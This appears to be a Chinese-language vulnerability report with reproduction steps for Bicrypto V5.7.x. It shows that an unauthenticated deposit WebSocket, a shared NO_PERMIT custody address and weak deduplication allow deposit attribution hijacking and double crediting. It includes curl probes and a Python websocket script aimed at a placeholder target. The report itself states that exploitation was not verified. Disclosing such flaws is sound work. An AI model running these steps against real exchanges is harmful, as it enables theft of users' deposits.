# Bicrypto ecosystem deposit：WS 充值监控未鉴权 + NO_PERMIT 共享托管地址 → 充值归属劫持/重复入账面

## 漏洞机制（三层叠加）
1. **地址共享**：NO_PERMIT 代币的充值地址是链级共享托管钱包。`GET /api/ecosystem/wallet/{currency}?contractType=NO_PERMIT&chain=ETH` 对任意两个不同用户账号返回**同一个链上地址**，地址不随用户绑定。
2. **WS 未鉴权**：负责把链上入账记到用户余额的 WS 路由 `/api/ecosystem/deposit`，源码 `index.ws.ts` 的 metadata 未设置 `requiresAuth` —— 不带任何 Cookie 即可完成 WebSocket 升级；订阅者身份直接取 query 的 `?userId=`。
3. **地址客户端可控 + 归属弱绑定**：NO_PERMIT 分支的监控地址完全由客户端 payload 指定：
   `const finalAddress = contractType === "NO_PERMIT" ? address : walletChain.address;`
   入账时以**订阅者自己的 wallet** 记账、去重键仅为 `trxId+walletId` → 攻击者可监听共享地址把他人充值记到自己（或任意 userId）名下；多个用户监听同一地址还会对同一笔充值各自入账一次（重复入账）。

## 前置条件
- 目标为 Bicrypto V5.7.x（ecosystem 模块启用），存在 `contractType=NO_PERMIT` 的币种（如 USDT）。
- WS 建连**无需任何凭据**；要把入账记到指定用户，需已知该用户 userId UUID（自注册账号登录后 JWT 的 `sub.id` 即为 userId，注册通常无需邮箱验证）。
- 共享充值地址：用任一普通注册会话从 wallet 接口取得（见步骤①）；同一地址对所有用户相同，拿到一次即可。

## 复现步骤
### ① 确认共享地址（判据：两个不同账号拿到同一地址）
```
curl -sk -H "Cookie: sessionId=<A>" "https://<TARGET>/api/ecosystem/wallet/USDT?contractType=NO_PERMIT&chain=ETH"
→ 200 {"id":"4e4f0d59-2fea-4344-ba51-41c49f2b03ce","address":"0x7DC6f59D8005A1A3910B705215D9321869F63f66","chain":"ETH","network":"mainnet"}
（连打 5 次同一地址）
curl -sk -H "Cookie: sessionId=<B>" 同 URL → 同一 address  ⇒ 地址无用户绑定
```

### ② 验证 WS 路由未鉴权（不带任何 Cookie）
```python
import asyncio, json, websockets
async def main():
    async with websockets.connect("wss://<TARGET>/api/ecosystem/deposit?userId=<自己或目标的userId>") as ws:
        print("OPEN ok")
        await ws.send(json.dumps({"payload":{"currency":"USDT","chain":"ETH",
                "address":"0x7DC6f59D8005A1A3910B705215D9321869F63f66"}}))
        try:
            msg = await asyncio.wait_for(ws.recv(), timeout=6)
            print("MSG:", msg)
        except asyncio.TimeoutError:
            print("6s 无消息，连接保持未关闭（handler 无返回体）")
asyncio.run(main())
```
判据：`OPEN ok`、无 401/403、连接不被服务端关闭 ⇒ 路由未鉴权且接受客户端任意 address。

### ③ 归属劫持面（源码判据）
- `backend/src/api/(ext)/ecosystem/deposit/index.ws.ts`：metadata={}（未设 requiresAuth）；
  `finalAddress = contractType === "NO_PERMIT" ? address : walletChain.address;`
  `createMonitor(chain, { wallet, chain, currency, address: finalAddress, contractType });`
- `backend/src/api/(ext)/ecosystem/utils/wallet.ts:1295-1313`：
  `wallet = await models.wallet.findOne({ where: { id: trx.id } });` — 入账钱包 = 订阅者 wallet
  `transaction.findOne({ where: { trxId: trx.hash, walletId: wallet.id } })` — 去重仅 trxId+walletId
  ⇒ 同一笔链上入账可被每个监听者各记一次；监听时换 `?userId=<他人UUID>` 可记到任意用户。

## 判据汇总
- 步骤①两账号同地址 ⇒ NO_PERMIT 地址为链级共享托管、无用户绑定。
- 步骤②无 Cookie OPEN 且不被踢 ⇒ WS 路由未鉴权。
- 步骤③源码 ⇒ 入账钱包=订阅者、去重键弱（可重复入账）。

## 失败时的常见原因
- WS 升级得 401/连接被立即关闭：目标版本已给该路由 metadata 补 requiresAuth（修复版），本洞不成立。
- `/api/ecosystem/wallet/*` 404：ecosystem 模块未启用或路由前缀不同（以 /swagger.json 路由表核对）。
- `contractType=NO_PERMIT` 不存在：本洞仅 NO_PERMIT 分支成立——PERMIT 分支地址取自 `walletChain.address`（用户绑定），监控地址不可客户端指定，劫持面不同。

## 未尽事项（如实）
本轮仅确证：共享地址（步骤①）+ WS 未鉴权（步骤②）+ 源码级归属劫持面（步骤③）。
**未发起真实链上微额转账，"凭空余额/资金到账"未验证 ⇒ 最终利用记为未成功**；卡点：需要一笔真实链上微额入账（打到共享地址）来闭环验证入账归属与重复入账。